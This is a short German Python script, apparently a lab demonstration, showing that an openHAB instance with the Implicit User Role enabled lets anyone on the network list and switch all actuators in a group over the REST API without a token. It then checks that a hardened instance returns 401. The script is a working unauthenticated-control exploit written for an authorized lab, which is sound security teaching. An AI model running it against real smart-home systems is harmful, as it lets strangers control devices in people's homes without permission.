"""Szenario A: Unautorisierte Zustandsmanipulation (ohne Anmeldung).

Zeigt, dass bei aktiver Implicit User Role jeder im Netz ohne Token nicht nur EIN
Item, sondern saemtliche Aktoren auslesen und schalten kann. Das Skript liest die
Mitglieder der Gruppe gLAB_Aktoren und schaltet sie - und weist nach, dass das
gehaertete System dieselben Anfragen mit 401 abweist. Nur im eigenen Labor an
eigenen oder freigegebenen Systemen.
"""
import requests

from _lab import banner, bestaetige, cfg

GRUPPE = "gLAB_Aktoren"


def aktoren(url):
    """Liest die Mitglieder der Aktor-Gruppe (ohne Token)."""
    r = requests.get(f"{url}/rest/items/{GRUPPE}", timeout=5)
    r.raise_for_status()
    return [m["name"] for m in r.json().get("members", [])]


def zustand(url, item):
    """Liest den Zustand eines Items (ohne Token)."""
    return requests.get(f"{url}/rest/items/{item}/state", timeout=5).text.strip()


def schalte(url, item, befehl):
    """Sendet einen Befehl OHNE Authorization-Kopfzeile. Gibt den HTTP-Code zurueck."""
    r = requests.post(f"{url}/rest/items/{item}", data=befehl,
                      headers={"Content-Type": "text/plain"}, timeout=5)
    return r.status_code


def main():
    banner("Szenario A - alle Aktoren ohne Anmeldung schalten")
    vuln = cfg("OH_URL_VULN", "http://10.42.0.10:8080")
    hard = cfg("OH_URL_HARD", "https://10.42.0.11")
    bestaetige(f"{vuln} (verwundbar) / {hard} (gehaertet)")

    print(f"\n[verwundbar] Aktoren in {GRUPPE} ohne Token auslesen und schalten:")
    for item in aktoren(vuln):
        vorher = zustand(vuln, item)
        code = schalte(vuln, item, "ON")
        print(f"    {item:<22} {vorher:>6} -> ON   (HTTP {code})")

    print("\n[gehaertet] Gegenprobe: dieselbe Anfrage ohne Token")
    try:
        code = schalte(hard, "LAB_Licht_Flur", "ON")
        print(f"    POST ohne Token -> HTTP {code} (erwartet: 401)")
    except requests.RequestException as fehler:
        print("    Keine Antwort (z. B. nur ueber Proxy erreichbar):", fehler)


if __name__ == "__main__":
    main()
